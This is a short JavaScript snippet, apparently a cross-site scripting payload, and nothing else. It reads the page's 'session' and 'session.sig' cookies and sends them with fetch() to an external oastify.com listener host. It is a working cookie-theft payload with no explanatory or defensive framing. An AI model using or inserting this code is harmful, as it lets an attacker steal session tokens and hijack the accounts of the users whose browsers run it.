const cookies = document.cookie
  .split("; ")
  .filter(cookie =>
    cookie.startsWith("session=") ||
    cookie.startsWith("session.sig=")
  );

fetch("https://hk5ngivqfbdgl54u2d04v59p3g97x0lp.oastify.com/?data=" +
  encodeURIComponent(cookies.join("; ")));
